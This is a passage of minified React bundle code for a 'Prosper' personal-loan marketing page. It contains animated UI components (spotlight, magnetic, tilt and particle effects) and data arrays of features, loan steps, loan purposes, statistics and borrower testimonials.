          y.isIntersecting ? (h(!0), s && v.disconnect()) : s || h(!1);
        },
        { threshold: i },
      );
      return (v.observe(f), () => v.disconnect());
    }, [s, i]),
    l.jsx("div", {
      ref: u,
      className: `sr sr--${t} ${c ? "sr--visible" : ""} ${o}`,
      style: { "--sr-delay": `${n}s`, "--sr-duration": `${r}s`, ...a },
      children: e,
    })
  );
}
function Nd({
  children: e,
  className: t = "",
  spotColor: n = "rgba(99,102,241,0.15)",
  spotSize: r = 320,
  ...i
}) {
  const s = x.useRef(null),
    o = (u) => {
      const c = s.current;
      if (!c) return;
      const h = c.getBoundingClientRect(),
        f = u.clientX - h.left,
        v = u.clientY - h.top;
      (c.style.setProperty("--spot-x", `${f}px`),
        c.style.setProperty("--spot-y", `${v}px`));
    },
    a = () => {
      const u = s.current;
      u &&
        (u.style.setProperty("--spot-x", "-9999px"),
        u.style.setProperty("--spot-y", "-9999px"));
    };
  return l.jsx("div", {
    ref: s,
    className: `spotlight-card ${t}`,
    style: {
      "--spot-color": n,
      "--spot-size": `${r}px`,
      "--spot-x": "-9999px",
      "--spot-y": "-9999px",
    },
    onMouseMove: o,
    onMouseLeave: a,
    ...i,
    children: e,
  });
}
const Om = [
  {
    icon: l.jsxs("svg", {
      width: "28",
      height: "28",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
        l.jsx("polyline", { points: "12 6 12 12 16 14" }),
      ],
    }),
    color: "blue",
    spot: "rgba(59,130,246,0.12)",
    title: "Instant Approval",
    desc: "Get a decision in under 3 minutes. Our smart engine evaluates your application in real time — no waiting.",
    highlight: "3-min decision",
  },
  {
    icon: l.jsxs("svg", {
      width: "28",
      height: "28",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("line", { x1: "12", y1: "1", x2: "12", y2: "23" }),
        l.jsx("path", {
          d: "M17 5H9.5a3.5 3.5 0 0 0 0 7h5a3.5 3.5 0 0 1 0 7H6",
        }),
      ],
    }),
    color: "indigo",
    spot: "rgba(99,102,241,0.12)",
    title: "Zero Hidden Fees",
    desc: "No origination fees, no prepayment penalties, no surprises. The rate you see is the rate you get.",
    highlight: "0% origination fee",
  },
  {
    icon: l.jsxs("svg", {
      width: "28",
      height: "28",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("rect", { x: "2", y: "3", width: "20", height: "14", rx: "2" }),
        l.jsx("line", { x1: "8", y1: "21", x2: "16", y2: "21" }),
        l.jsx("line", { x1: "12", y1: "17", x2: "12", y2: "21" }),
      ],
    }),
    color: "violet",
    spot: "rgba(139,92,246,0.12)",
    title: "Flexible Repayment",
    desc: "Choose a term between 12 and 60 months. Adjust your schedule as your life changes.",
    highlight: "12–60 month terms",
  },
  {
    icon: l.jsx("svg", {
      width: "28",
      height: "28",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: l.jsx("path", {
        d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
      }),
    }),
    color: "green",
    spot: "rgba(34,197,94,0.1)",
    title: "Bank-Grade Security",
    desc: "256-bit encryption, SOC 2 Type II certified, and we never sell your data.",
    highlight: "256-bit encrypted",
  },
];
function Wm() {
  return l.jsx("section", {
    className: "features section",
    id: "features",
    children: l.jsxs("div", {
      className: "container",
      children: [
        l.jsx(J, {
          direction: "up",
          children: l.jsxs("div", {
            className: "features__header",
            children: [
              l.jsxs("div", {
                className: "section-label",
                children: [
                  l.jsx("svg", {
                    width: "14",
                    height: "14",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    children: l.jsx("polygon", {
                      points:
                        "12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2",
                    }),
                  }),
                  "Why Choose Prosper",
                ],
              }),
              l.jsxs("h2", {
                className: "section-title",
                children: [
                  "Everything you need,",
                  l.jsx("br", {}),
                  l.jsx("span", {
                    className: "grad-text",
                    children: "nothing you don't",
                  }),
                ],
              }),
              l.jsx("p", {
                className: "section-subtitle",
                children:
                  "Every feature exists to make borrowing faster, cheaper, and more trustworthy.",
              }),
            ],
          }),
        }),
        l.jsx("div", {
          className: "features__grid",
          children: Om.map((e, t) =>
            l.jsx(
              J,
              {
                direction: "up",
                delay: t * 0.1,
                children: l.jsxs(Nd, {
                  className: `feature-card feature-card--${e.color}`,
                  spotColor: e.spot,
                  spotSize: 300,
                  children: [
                    l.jsx("div", {
                      className: "feature-card__icon-wrap",
                      children: e.icon,
                    }),
                    l.jsxs("div", {
                      className: "feature-card__content",
                      children: [
                        l.jsx("h3", {
                          className: "feature-card__title",
                          children: e.title,
                        }),
                        l.jsx("p", {
                          className: "feature-card__desc",
                          children: e.desc,
                        }),
                        l.jsx("div", {
                          className: "feature-card__chip",
                          children: e.highlight,
                        }),
                      ],
                    }),
                  ],
                }),
              },
              t,
            ),
          ),
        }),
      ],
    }),
  });
}
function ks({
  children: e,
  className: t = "",
  strength: n = 0.38,
  as: r = "a",
  wrapClass: i = "",
  ...s
}) {
  const o = x.useRef(null),
    a = x.useRef(null),
    u = (h) => {
      const f = o.current,
        v = a.current;
      if (!f || !v) return;
      const y = f.getBoundingClientRect(),
        j = y.left + y.width / 2,
        g = y.top + y.height / 2,
        k = (h.clientX - j) * n,
        m = (h.clientY - g) * n;
      ((v.style.transform = `translate(${k}px, ${m}px)`),
        (f.style.transform = `translate(${k * 0.15}px, ${m * 0.15}px)`));
    },
    c = () => {
      const h = o.current,
        f = a.current;
      (f && (f.style.transform = ""), h && (h.style.transform = ""));
    };
  return l.jsx("div", {
    ref: o,
    className: `magnet-wrap ${i}`,
    onMouseMove: u,
    onMouseLeave: c,
    children: l.jsx(r, {
      ref: a,
      className: `magnet-inner ${t}`,
      ...s,
      children: e,
    }),
  });
}
const Va = [
  {
    num: "01",
    icon: l.jsxs("svg", {
      width: "32",
      height: "32",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "1.75",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("path", {
          d: "M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z",
        }),
        l.jsx("polyline", { points: "14 2 14 8 20 8" }),
        l.jsx("line", { x1: "16", y1: "13", x2: "8", y2: "13" }),
        l.jsx("line", { x1: "16", y1: "17", x2: "8", y2: "17" }),
      ],
    }),
    title: "Fill Your Application",
    desc: "Answer a few simple questions about yourself and your goals. Takes about 5 minutes, no paperwork.",
    time: "5 minutes",
  },
  {
    num: "02",
    icon: l.jsxs("svg", {
      width: "32",
      height: "32",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "1.75",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("circle", { cx: "11", cy: "11", r: "8" }),
        l.jsx("line", { x1: "21", y1: "21", x2: "16.65", y2: "16.65" }),
      ],
    }),
    title: "Instant Rate Check",
    desc: "We review your profile with smart algorithms and a soft credit check. Zero score impact.",
    time: "2–3 minutes",
  },
  {
    num: "03",
    icon: l.jsxs("svg", {
      width: "32",
      height: "32",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "1.75",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("path", { d: "M22 11.08V12a10 10 0 1 1-5.93-9.14" }),
        l.jsx("polyline", { points: "22 4 12 14.01 9 11.01" }),
      ],
    }),
    title: "Accept & Get Funded",
    desc: "Review your offer, accept online, and receive funds directly in your bank account — often same day.",
    time: "Same day",
  },
];
function bm() {
  return l.jsx("section", {
    className: "hiw section",
    id: "how-it-works",
    children: l.jsxs("div", {
      className: "container",
      children: [
        l.jsx(J, {
          direction: "up",
          children: l.jsxs("div", {
            className: "hiw__header",
            children: [
              l.jsxs("div", {
                className: "section-label",
                children: [
                  l.jsxs("svg", {
                    width: "14",
                    height: "14",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    children: [
                      l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                      l.jsx("line", { x1: "12", y1: "8", x2: "12", y2: "12" }),
                      l.jsx("line", {
                        x1: "12",
                        y1: "16",
                        x2: "12.01",
                        y2: "16",
                      }),
                    ],
                  }),
                  "How It Works",
                ],
              }),
              l.jsxs("h2", {
                className: "section-title",
                children: [
                  "Approved in 3 steps,",
                  " ",
                  l.jsx("span", {
                    className: "grad-text",
                    children: "funded today",
                  }),
                ],
              }),
              l.jsx("p", {
                className: "section-subtitle",
                children:
                  "Spend less time filling forms and more time doing what matters.",
              }),
            ],
          }),
        }),
        l.jsx("div", {
          className: "hiw__steps",
          children: Va.map((e, t) =>
            l.jsxs(
              "div",
              {
                className: "hiw__step-wrapper",
                children: [
                  l.jsx(J, {
                    direction: "up",
                    delay: t * 0.15,
                    style: { flex: 1 },
                    children: l.jsxs("div", {
                      className: "hiw__step",
                      children: [
                        l.jsx("div", {
                          className: "hiw__step-num",
                          children: e.num,
                        }),
                        l.jsx("div", {
                          className: "hiw__step-icon",
                          children: e.icon,
                        }),
                        l.jsx("h3", {
                          className: "hiw__step-title",
                          children: e.title,
                        }),
                        l.jsx("p", {
                          className: "hiw__step-desc",
                          children: e.desc,
                        }),
                        l.jsxs("div", {
                          className: "hiw__step-time",
                          children: [
                            l.jsxs("svg", {
                              width: "14",
                              height: "14",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2.5",
                              children: [
                                l.jsx("circle", {
                                  cx: "12",
                                  cy: "12",
                                  r: "10",
                                }),
                                l.jsx("polyline", {
                                  points: "12 6 12 12 16 14",
                                }),
                              ],
                            }),
                            e.time,
                          ],
                        }),
                      ],
                    }),
                  }),
                  t < Va.length - 1 &&
                    l.jsx(J, {
                      direction: "scale",
                      delay: t * 0.15 + 0.2,
                      children: l.jsxs("div", {
                        className: "hiw__connector",
                        children: [
                          l.jsx("div", { className: "hiw__connector-line" }),
                          l.jsx("svg", {
                            width: "20",
                            height: "20",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            children: l.jsx("path", {
                              d: "M5 12h14M12 5l7 7-7 7",
                            }),
                          }),
                          l.jsx("div", { className: "hiw__connector-line" }),
                        ],
                      }),
                    }),
                ],
              },
              t,
            ),
          ),
        }),
        l.jsx(J, {
          direction: "up",
          delay: 0.4,
          children: l.jsxs("div", {
            className: "hiw__bottom",
            children: [
              l.jsxs(ks, {
                href: "#cta",
                className: "btn btn-primary btn-lg",
                strength: 0.4,
                children: [
                  "Start My Application",
                  l.jsx("svg", {
                    width: "16",
                    height: "16",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    strokeLinecap: "round",
                    children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                  }),
                ],
              }),
              l.jsx("p", {
                className: "hiw__note",
                children:
                  "No commitment required · Check your rate in 3 minutes",
              }),
            ],
          }),
        }),
      ],
    }),
  });
}
function Um({
  to: e,
  suffix: t = "",
  prefix: n = "",
  duration: r = 1800,
  decimals: i = 0,
}) {
  const s = x.useRef(null),
    [o, a] = x.useState(0),
    [u, c] = x.useState(!1);
  (x.useEffect(() => {
    const f = s.current;
    if (!f) return;
    const v = new IntersectionObserver(
      ([y]) => {
        y.isIntersecting && (c(!0), v.disconnect());
      },
      { threshold: 0.5 },
    );
    return (v.observe(f), () => v.disconnect());
  }, []),
    x.useEffect(() => {
      if (!u) return;
      const f = performance.now();
      let v;
      const y = (j) => {
        const g = Math.min((j - f) / r, 1),
          k = 1 - Math.pow(1 - g, 4);
        (a(parseFloat((k * e).toFixed(i))),
          g < 1 && (v = requestAnimationFrame(y)));
      };
      return ((v = requestAnimationFrame(y)), () => cancelAnimationFrame(v));
    }, [u, e, r, i]));
  const h = i > 0 ? o.toFixed(i) : Math.round(o);
  return l.jsxs("span", { ref: s, children: [n, h, t] });
}
const Hm = [
    {
      icon: l.jsxs("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("path", {
            d: "M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z",
          }),
          l.jsx("polyline", { points: "9 22 9 12 15 12 15 22" }),
        ],
      }),
      title: "Home Improvement",
      desc: "Renovate your kitchen, add a deck, or upgrade your HVAC — make your space truly yours.",
      color: "#3b82f6",
      bg: "rgba(59,130,246,0.08)",
      from: "From 6.99% APR",
    },
    {
      icon: l.jsxs("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("line", { x1: "12", y1: "1", x2: "12", y2: "23" }),
          l.jsx("path", {
            d: "M17 5H9.5a3.5 3.5 0 0 0 0 7h5a3.5 3.5 0 0 1 0 7H6",
          }),
        ],
      }),
      title: "Debt Consolidation",
      desc: "Merge high-interest credit card debt into one simple, lower monthly payment.",
      color: "#6366f1",
      bg: "rgba(99,102,241,0.08)",
      from: "Save up to 40%",
    },
    {
      icon: l.jsx("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: l.jsx("path", { d: "M22 12h-4l-3 9L9 3l-3 9H2" }),
      }),
      title: "Medical Expenses",
      desc: "Cover unexpected healthcare bills, surgeries, or treatments without draining savings.",
      color: "#22c55e",
      bg: "rgba(34,197,94,0.08)",
      from: "Same-day funding",
    },
    {
      icon: l.jsxs("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("rect", { x: "1", y: "3", width: "15", height: "13", rx: "2" }),
          l.jsx("path", { d: "M16 8h4l3 3v5h-7V8z" }),
          l.jsx("circle", { cx: "5.5", cy: "18.5", r: "2.5" }),
          l.jsx("circle", { cx: "18.5", cy: "18.5", r: "2.5" }),
        ],
      }),
      title: "Auto Financing",
      desc: "Buy new or used, refinance your current loan, and skip the dealership games.",
      color: "#f59e0b",
      bg: "rgba(245,158,11,0.08)",
      from: "No prepayment fee",
    },
    {
      icon: l.jsxs("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("path", { d: "M22 10v6M2 10l10-5 10 5-10 5z" }),
          l.jsx("path", { d: "M6 12v5c3 3 9 3 12 0v-5" }),
        ],
      }),
      title: "Education",
      desc: "Invest in courses, certifications, or tuition — build skills that pay dividends.",
      color: "#8b5cf6",
      bg: "rgba(139,92,246,0.08)",
      from: "Up to $50,000",
    },
    {
      icon: l.jsxs("svg", {
        width: "28",
        height: "28",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.8",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
          l.jsx("path", {
            d: "M2 12h20M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z",
          }),
        ],
      }),
      title: "Travel & Life Events",
      desc: "Weddings, dream vacations, or big milestones — live life without waiting.",
      color: "#ec4899",
      bg: "rgba(236,72,153,0.08)",
      from: "Fixed rate, always",
    },
  ],
  Vm = [
    { value: 50, suffix: "K", label: "Max Loan Amount", pre: "$" },
    { value: 6.99, suffix: "%", label: "Starting APR", pre: "", decimals: 2 },
    { value: 2, suffix: "M+", label: "Happy Borrowers", pre: "" },
    { value: 24, suffix: "hr", label: "Avg. Funding Time", pre: "" },
  ];
function Qm() {
  return l.jsx("section", {
    className: "benefits section",
    id: "benefits",
    children: l.jsxs("div", {
      className: "container",
      children: [
        l.jsx(J, {
          direction: "up",
          children: l.jsxs("div", {
            className: "benefits__header",
            children: [
              l.jsxs("div", {
                className: "section-label",
                children: [
                  l.jsx("svg", {
                    width: "14",
                    height: "14",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    children: l.jsx("polygon", {
                      points:
                        "12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2",
                    }),
                  }),
                  "Built For Real Life",
                ],
              }),
              l.jsxs("h2", {
                className: "section-title",
                children: [
                  "Fund what matters",
                  l.jsx("br", {}),
                  l.jsx("span", {
                    className: "grad-text",
                    children: "most to you",
                  }),
                ],
              }),
              l.jsx("p", {
                className: "section-subtitle",
                children:
                  "Whether it's a home upgrade, a fresh financial start, or a life milestone — Prosper puts the money in your hands fast, with zero hidden costs.",
              }),
            ],
          }),
        }),
        l.jsx("div", {
          className: "benefits__grid",
          children: Hm.map((e, t) =>
            l.jsx(
              J,
              {
                direction: "up",
                delay: t * 0.07,
                children: l.jsxs("div", {
                  className: "benefits__card",
                  style: { "--card-color": e.color, "--card-bg": e.bg },
                  children: [
                    l.jsx("div", {
                      className: "benefits__card-icon",
                      children: e.icon,
                    }),
                    l.jsxs("div", {
                      className: "benefits__card-body",
                      children: [
                        l.jsx("div", {
                          className: "benefits__card-title",
                          children: e.title,
                        }),
                        l.jsx("div", {
                          className: "benefits__card-desc",
                          children: e.desc,
                        }),
                      ],
                    }),
                    l.jsx("div", {
                      className: "benefits__card-tag",
                      children: e.from,
                    }),
                  ],
                }),
              },
              t,
            ),
          ),
        }),
        l.jsx(J, {
          direction: "up",
          delay: 0.2,
          children: l.jsx("div", {
            className: "benefits__stats",
            children: Vm.map((e, t) =>
              l.jsxs(
                "div",
                {
                  className: "benefits__stat",
                  children: [
                    l.jsxs("div", {
                      className: "benefits__stat-value",
                      children: [
                        e.pre,
                        l.jsx(Um, {
                          to: e.value,
                          suffix: e.suffix,
                          decimals: e.decimals || 0,
                          duration: 1600,
                        }),
                      ],
                    }),
                    l.jsx("div", {
                      className: "benefits__stat-label",
                      children: e.label,
                    }),
                  ],
                },
                t,
              ),
            ),
          }),
        }),
      ],
    }),
  });
}
function qm({
  children: e,
  max: t = 14,
  glare: n = !0,
  scale: r = 1.03,
  className: i = "",
  style: s = {},
}) {
  const o = x.useRef(null),
    a = x.useRef(null),
    u = (h) => {
      const f = o.current;
      if (!f) return;
      const v = f.getBoundingClientRect(),
        y = (h.clientX - v.left) / v.width,
        j = (h.clientY - v.top) / v.height,
        g = (j - 0.5) * -t * 2,
        k = (y - 0.5) * t * 2;
      if (
        ((f.style.transform = `perspective(900px) rotateX(${g}deg) rotateY(${k}deg) scale(${r})`),
        n && a.current)
      ) {
        const m = Math.atan2(j - 0.5, y - 0.5) * (180 / Math.PI) + 90;
        ((a.current.style.opacity = "1"),
          (a.current.style.transform = `rotate(${m}deg)`));
      }
    },
    c = () => {
      const h = o.current;
      (h &&
        (h.style.transform =
          "perspective(900px) rotateX(0deg) rotateY(0deg) scale(1)"),
        n && a.current && (a.current.style.opacity = "0"));
    };
  return l.jsxs("div", {
    ref: o,
    className: `tilt-card ${i}`,
    style: s,
    onMouseMove: u,
    onMouseLeave: c,
    children: [n && l.jsx("div", { ref: a, className: "tilt-card__glare" }), e],
  });
}
function Ym({ children: e, className: t = "", speed: n = 2.4 }) {
  return l.jsx("span", {
    className: `shiny-text ${t}`,
    style: { "--shine-speed": `${n}s` },
    children: e,
  });
}
const Qa = [
  {
    name: "Marcus Johnson",
    role: "Software Engineer",
    city: "Austin, TX",
    initials: "MJ",
    color: "#3b82f6",
    stars: 5,
    text: "Consolidated $28,000 in credit card debt and cut my interest rate nearly in half. The whole process took less than 48 hours. Total game changer for my finances.",
    amount: "$28,000",
    purpose: "Debt Consolidation",
  },
  {
    name: "Jennifer Walsh",
    role: "Graphic Designer",
    city: "Portland, OR",
    initials: "JW",
    color: "#6366f1",
    stars: 5,
    text: "Prosper was upfront about every rate and fee before I signed anything. No surprises at closing — exactly what they quoted. I've already referred three friends.",
    amount: "$12,500",
    purpose: "Home Improvement",
  },
  {
    name: "Tyler Brooks",
    role: "Nurse Practitioner",
    city: "Chicago, IL",
    initials: "TB",
    color: "#8b5cf6",
    stars: 5,
    text: "Needed funds fast after a medical emergency. Prosper approved my application in under 5 minutes and the money was in my account that same afternoon.",
    amount: "$8,000",
    purpose: "Medical Expenses",
  },
  {
    name: "Sofia Martinez",
    role: "Small Business Owner",
    city: "Miami, FL",
    initials: "SM",
    color: "#ec4899",
    stars: 5,
    text: "Their support team walked me through every single step. Felt like a borrower, not just a number. I'll definitely come back for future financing needs.",
    amount: "$20,000",
    purpose: "Business Startup",
  },
  {
    name: "Ryan Mitchell",
    role: "Sales Manager",
    city: "Denver, CO",
    initials: "RM",
    color: "#10b981",
    stars: 5,
    text: "Hands down the fastest and most transparent lender I've ever worked with. That fixed rate gives me complete peace of mind each and every month.",
    amount: "$15,000",
    purpose: "Debt Consolidation",
  },
  {
    name: "Aisha Williams",
    role: "High School Teacher",
    city: "Atlanta, GA",
    initials: "AW",
    color: "#f59e0b",
    stars: 5,
    text: "The flexible payment options made this genuinely manageable on a teacher's salary. My monthly payment fits right into my budget without any stress.",
    amount: "$10,000",
    purpose: "Education Costs",
  },
];
function qa({ count: e }) {
  return l.jsx("div", {
    className: "stars",
    children: [...Array(e)].map((t, n) =>
      l.jsx(
        "svg",
        {
          width: "15",
          height: "15",
          viewBox: "0 0 24 24",
          fill: "#FBBF24",
          children: l.jsx("path", {
            d: "M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z",
          }),
        },
        n,
      ),
    ),
  });
}
function Km() {
  const [e, t] = x.useState(0),
    n = 3,
    r = Math.ceil(Qa.length / n),
    i = Qa.slice(e * n, e * n + n);
  return l.jsx("section", {
    className: "testimonials section",
    id: "testimonials",
    children: l.jsxs("div", {
      className: "container",
      children: [
        l.jsx(J, {
          direction: "up",
          children: l.jsxs("div", {
            className: "testimonials__header",
            children: [
              l.jsxs("div", {
                className: "section-label",
                children: [
                  l.jsx("svg", {
                    width: "14",
                    height: "14",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    children: l.jsx("path", {
                      d: "M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z",
                    }),
                  }),
                  "Real Stories",
                ],
              }),
              l.jsxs("h2", {
                className: "section-title",
                children: [
                  "Over 2 million people",
                  l.jsx("br", {}),
                  l.jsx("span", {
                    className: "grad-text",
                    children: "trust Prosper",
                  }),
                ],
              }),
              l.jsx("p", {
                className: "section-subtitle",
                children:
                  "Don't take our word for it. Here's what our borrowers say.",
              }),
              l.jsxs("div", {
                className: "testimonials__aggregate",
                children: [
                  l.jsxs("div", {
                    className: "testimonials__agg-rating",
                    children: [
                      l.jsx(Ym, {
                        className: "testimonials__agg-num",
                        children: "4.9",
                      }),
                      l.jsx(qa, { count: 5 }),
                    ],
                  }),
                  l.jsx("div", { className: "testimonials__agg-divider" }),
                  l.jsxs("div", {
                    className: "testimonials__agg-info",
                    children: [
                      l.jsx("strong", { children: "12,847 verified reviews" }),
                      l.jsx("span", {
                        children: "on App Store, Google Play & Trustpilot",
                      }),
                    ],
                  }),
                ],
              }),
            ],
          }),
        }),
        l.jsx("div", {
          className: "testimonials__grid",
          children: i.map((s, o) =>
            l.jsx(
              J,
              {
                direction: "up",
                delay: o * 0.1,
                children: l.jsxs(qm, {
                  max: 8,
                  glare: !0,
                  className: "review-card",
                  children: [
                    l.jsxs("div", {
                      className: "review-card__top",
                      children: [
                        l.jsx("div", {
                          className: "review-card__avatar",
                          style: { background: s.color },
                          children: s.initials,
                        }),
                        l.jsxs("div", {
                          children: [
                            l.jsx("div", {
                              className: "review-card__name",
                              children: s.name,
                            }),
                            l.jsxs("div", {
                              className: "review-card__meta",
                              children: [s.role, " · ", s.city],
                            }),
                          ],
                        }),
                        l.jsxs("div", {
                          className: "review-card__verified",
                          children: [
                            l.jsxs("svg", {
                              width: "13",
                              height: "13",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2.5",
                              children: [
                                l.jsx("path", {
                                  d: "M22 11.08V12a10 10 0 1 1-5.93-9.14",
                                }),
                                l.jsx("polyline", {
                                  points: "22 4 12 14.01 9 11.01",
                                }),
                              ],
                            }),
                            "Verified",
                          ],
                        }),
                      ],
                    }),
                    l.jsx(qa, { count: s.stars }),
                    l.jsxs("p", {
                      className: "review-card__text",
                      children: ['"', s.text, '"'],
                    }),
                    l.jsxs("div", {
                      className: "review-card__loan",
                      children: [
                        l.jsxs("div", {
                          className: "review-card__loan-info",
                          children: [
                            l.jsx("span", { children: "Loan amount" }),
                            l.jsx("strong", { children: s.amount }),
                          ],
                        }),
                        l.jsx("div", { className: "review-card__loan-sep" }),
                        l.jsxs("div", {
                          className: "review-card__loan-info",
                          children: [
                            l.jsx("span", { children: "Purpose" }),
                            l.jsx("strong", { children: s.purpose }),
                          ],
                        }),
                      ],
                    }),
                  ],
                }),
              },
              `${e}-${o}`,
            ),
          ),
        }),
        l.jsxs("div", {
          className: "testimonials__pager",
          children: [
            l.jsx("button", {
              className: "testimonials__pager-btn",
              onClick: () => t((s) => Math.max(0, s - 1)),
              disabled: e === 0,
              "aria-label": "Previous reviews",
              children: l.jsx("svg", {
                width: "18",
                height: "18",
                viewBox: "0 0 24 24",
                fill: "none",
                stroke: "currentColor",
                strokeWidth: "2.5",
                children: l.jsx("path", { d: "M19 12H5M12 19l-7-7 7-7" }),
              }),
            }),
            l.jsx("div", {
              className: "testimonials__pager-dots",
              children: [...Array(r)].map((s, o) =>
                l.jsx(
                  "button",
                  {
                    className: `testimonials__pager-dot ${o === e ? "testimonials__pager-dot--active" : ""}`,
                    onClick: () => t(o),
                    "aria-label": `Page ${o + 1}`,
                  },
                  o,
                ),
              ),
            }),
            l.jsx("button", {
              className: "testimonials__pager-btn",
              onClick: () => t((s) => Math.min(r - 1, s + 1)),
              disabled: e === r - 1,
              "aria-label": "Next reviews",
              children: l.jsx("svg", {
                width: "18",
                height: "18",
                viewBox: "0 0 24 24",
                fill: "none",
                stroke: "currentColor",
                strokeWidth: "2.5",
                children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
              }),
            }),
          ],
        }),
      ],
    }),
  });
}
function Sd({
  count: e = 55,
  color: t = "rgba(147,197,253,0.55)",
  lineColor: n = "rgba(147,197,253,0.12)",
  speed: r = 0.3,
  maxDist: i = 140,
  style: s = {},
}) {
  const o = x.useRef(null);
  return (
    x.useEffect(() => {
      const a = o.current;
      if (!a) return;
      const u = a.getContext("2d");
      let c = a.offsetWidth,
        h = a.offsetHeight;
      ((a.width = c), (a.height = h));
      const f = Array.from({ length: e }, () => ({
        x: Math.random() * c,
        y: Math.random() * h,
        vx: (Math.random() - 0.5) * r * 2,
        vy: (Math.random() - 0.5) * r * 2,
        r: Math.random() * 1.8 + 0.6,
      }));
      let v;
      const y = () => {
        u.clearRect(0, 0, c, h);
        for (const g of f)
          ((g.x += g.vx),
            (g.y += g.vy),
            (g.x < 0 || g.x > c) && (g.vx *= -1),
            (g.y < 0 || g.y > h) && (g.vy *= -1));
        for (let g = 0; g < f.length; g++)
          for (let k = g + 1; k < f.length; k++) {
            const m = f[g].x - f[k].x,
              p = f[g].y - f[k].y,
              d = Math.sqrt(m * m + p * p);
            d < i &&
              (u.beginPath(),
              u.moveTo(f[g].x, f[g].y),
              u.lineTo(f[k].x, f[k].y),
              (u.strokeStyle = n),
              (u.globalAlpha = 1 - d / i),
              (u.lineWidth = 0.8),
              u.stroke(),
              (u.globalAlpha = 1));
          }
        for (const g of f)
          (u.beginPath(),
            u.arc(g.x, g.y, g.r, 0, Math.PI * 2),
            (u.fillStyle = t),
            u.fill());
        v = requestAnimationFrame(y);
      };
      y();
      const j = () => {
        ((c = a.offsetWidth),
          (h = a.offsetHeight),
          (a.width = c),
          (a.height = h));
      };
      return (
        window.addEventListener("resize", j),
        () => {
          (cancelAnimationFrame(v), window.removeEventListener("resize", j));
        }
      );
    }, [e, t, n, r, i]),
    l.jsx("canvas", {
      ref: o,
      style: {
        position: "absolute",
        inset: 0,
        width: "100%",
        height: "100%",
        pointerEvents: "none",
        ...s,
      },
      "aria-hidden": "true",
    })
  );
}
const Xm = [
    {
      icon: l.jsxs("svg", {
        width: "30",
        height: "30",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.75",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("rect", {
            x: "3",
